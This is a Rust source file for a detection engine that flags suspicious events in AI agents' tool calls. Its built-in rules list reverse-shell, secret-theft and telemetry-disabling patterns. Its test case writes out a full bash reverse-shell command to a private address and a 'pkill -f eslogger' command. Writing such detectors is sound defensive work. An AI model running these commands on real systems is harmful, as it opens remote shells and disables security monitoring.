use serde::{Deserialize, Serialize};
use thiserror::Error;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Event {
    pub id: String,
    #[serde(default)]
    pub event_type: String,
    #[serde(default)]
    pub tool: String,
    #[serde(default)]
    pub command: String,
    #[serde(default)]
    pub file: String,
    #[serde(default)]
    pub text: String,
    #[serde(default)]
    pub session_id: Option<String>,
    #[serde(default)]
    pub timestamp: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct DetectionRule {
    pub id: String,
    pub title: String,
    pub severity: Severity,
    #[serde(default)]
    pub event_types: Vec<String>,
    #[serde(default)]
    pub tools: Vec<String>,
    #[serde(default)]
    pub command_contains: Vec<String>,
    #[serde(default)]
    pub file_contains: Vec<String>,
    #[serde(default)]
    pub text_contains: Vec<String>,
    #[serde(default)]
    pub command_regex: Option<String>,
    #[serde(default)]
    pub file_regex: Option<String>,
    #[serde(default)]
    pub text_regex: Option<String>,
    #[serde(default)]
    pub mitre_atlas: Option<String>,
    #[serde(default)]
    pub mitre_attack: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Finding {
    pub rule_id: String,
    pub title: String,
    pub severity: Severity,
    pub event_ids: Vec<String>,
    #[serde(default)]
    pub mitre_atlas: Option<String>,
    #[serde(default)]
    pub mitre_attack: Option<String>,
}

#[derive(Debug, Error)]
pub enum DetectError {
    #[error("invalid json: {0}")]
    Json(#[from] serde_json::Error),
}

pub fn builtin_rules() -> Vec<DetectionRule> {
    vec![
        DetectionRule {
            id: "shell-exec".into(),
            title: "Shell command executed".into(),
            severity: Severity::Medium,
            event_types: vec!["tool_call".into()],
            tools: vec!["shell".into(), "bash".into(), "exec".into()],
            command_contains: vec![],
            file_contains: vec![],
            text_contains: vec![],
            command_regex: None,
            file_regex: None,
            text_regex: None,
            mitre_atlas: Some("AML.T0003".into()),
            mitre_attack: Some("T1059".into()),
        },
        DetectionRule {
            id: "reverse-shell".into(),
            title: "Reverse shell pattern".into(),
            severity: Severity::Critical,
            event_types: vec![],
            tools: vec![],
            command_contains: vec!["/dev/tcp/".into(), "bash -i".into(), "nc -e".into()],
            file_contains: vec![],
            text_contains: vec!["reverse shell".into()],
            command_regex: None,
            file_regex: None,
            text_regex: None,
            mitre_atlas: Some("AML.T0005".into()),
            mitre_attack: Some("T1059.004".into()),
        },
        DetectionRule {
            id: "secret-exfil".into(),
            title: "Secret exfiltration pattern".into(),
            severity: Severity::High,
            event_types: vec![],
            tools: vec![],
            command_contains: vec!["curl".into(), "wget".into()],
            file_contains: vec![".env".into(), "id_rsa".into(), ".aws/credentials".into()],
            text_contains: vec!["exfiltrate".into(), "webhook".into()],
            command_regex: None,
            file_regex: None,
            text_regex: None,
            mitre_atlas: Some("AML.T0010".into()),
            mitre_attack: Some("T1048".into()),
        },
        DetectionRule {
            id: "anti-telemetry".into(),
            title: "Anti-telemetry targeting".into(),
            severity: Severity::High,
            event_types: vec![],
            tools: vec![],
            command_contains: vec!["pkill -f eslogger".into(), "auditctl -e 0".into()],
            file_contains: vec![],
            text_contains: vec!["eslogger".into(), "auditd".into()],
            command_regex: None,
            file_regex: None,
            text_regex: None,
            mitre_atlas: Some("AML.T0012".into()),
            mitre_attack: Some("T1070".into()),
        },
        DetectionRule {
            id: "syscall-assembly".into(),
            title: "Direct syscall / assembly generation".into(),
            severity: Severity::High,
            event_types: vec![],
            tools: vec![],
            command_contains: vec!["syscall".into(), "int 0x80".into(), "__NR_".into()],
            file_contains: vec![],
            text_contains: vec!["execve".into(), "mov rax".into()],
            command_regex: None,
            file_regex: None,
            text_regex: None,
            mitre_atlas: Some("AML.T0008".into()),
            mitre_attack: Some("T1055".into()),
        },
        DetectionRule {
            id: "base64-payload".into(),
            title: "Base64 payload".into(),
            severity: Severity::Medium,
            event_types: vec![],
            tools: vec![],
            command_contains: vec!["base64 -d".into(), "base64 --decode".into()],
            file_contains: vec![],
            text_contains: vec!["base64".into()],
            command_regex: None,
            file_regex: None,
            text_regex: None,
            mitre_atlas: Some("AML.T0009".into()),
            mitre_attack: Some("T1027".into()),
        },
    ]
}

pub fn detect_events(events: &[Event], rules: &[DetectionRule]) -> Vec<Finding> {
    let mut findings = Vec::new();

    for rule in rules {
        let matched: Vec<String> = events
            .iter()
            .filter(|event| rule_matches(rule, event))
            .map(|event| event.id.clone())
            .collect();

        if !matched.is_empty() {
            findings.push(Finding {
                rule_id: rule.id.clone(),
                title: rule.title.clone(),
                severity: rule.severity,
                event_ids: matched,
                mitre_atlas: rule.mitre_atlas.clone(),
                mitre_attack: rule.mitre_attack.clone(),
            });
        }
    }

    findings
}

fn rule_matches(rule: &DetectionRule, event: &Event) -> bool {
    if !rule.event_types.is_empty()
        && !rule
            .event_types
            .iter()
            .any(|event_type| event_type == &event.event_type)
    {
        return false;
    }

    if !rule.tools.is_empty() && !rule.tools.iter().any(|tool| tool == &event.tool) {
        return false;
    }

    let command_lower = event.command.to_ascii_lowercase();
    let file_lower = event.file.to_ascii_lowercase();
    let text_lower = event.text.to_ascii_lowercase();

    if rule.command_contains.is_empty()
        && rule.file_contains.is_empty()
        && rule.text_contains.is_empty()
        && rule.command_regex.is_none()
        && rule.file_regex.is_none()
        && rule.text_regex.is_none()
    {
        return true;
    }

    rule.command_contains
        .iter()
        .any(|needle| command_lower.contains(&needle.to_ascii_lowercase()))
        || rule
            .file_contains
            .iter()
            .any(|needle| file_lower.contains(&needle.to_ascii_lowercase()))
        || rule
            .text_contains
            .iter()
            .any(|needle| text_lower.contains(&needle.to_ascii_lowercase()))
        || regex_matches(rule.command_regex.as_deref(), &event.command)
        || regex_matches(rule.file_regex.as_deref(), &event.file)
        || regex_matches(rule.text_regex.as_deref(), &event.text)
}

fn regex_matches(pattern: Option<&str>, text: &str) -> bool {
    match pattern {
        Some(pattern) => regex::RegexBuilder::new(pattern)
            .case_insensitive(true)
            .build()
            .map(|re| re.is_match(text))
            .unwrap_or(false),
        None => false,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_reverse_shell_and_anti_telemetry() {
        let events = vec![
            Event {
                id: "e1".into(),
                event_type: "tool_call".into(),
                tool: "shell".into(),
                command: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1".into(),
                file: String::new(),
                text: String::new(),
                session_id: None,
                timestamp: None,
            },
            Event {
                id: "e2".into(),
                event_type: "tool_call".into(),
                tool: "shell".into(),
                command: "pkill -f eslogger".into(),
                file: String::new(),
                text: String::new(),
                session_id: None,
                timestamp: None,
            },
        ];

        let findings = detect_events(&events, &builtin_rules());
        assert!(findings.iter().any(|f| f.rule_id == "reverse-shell"));
        assert!(findings.iter().any(|f| f.rule_id == "anti-telemetry"));
    }
}
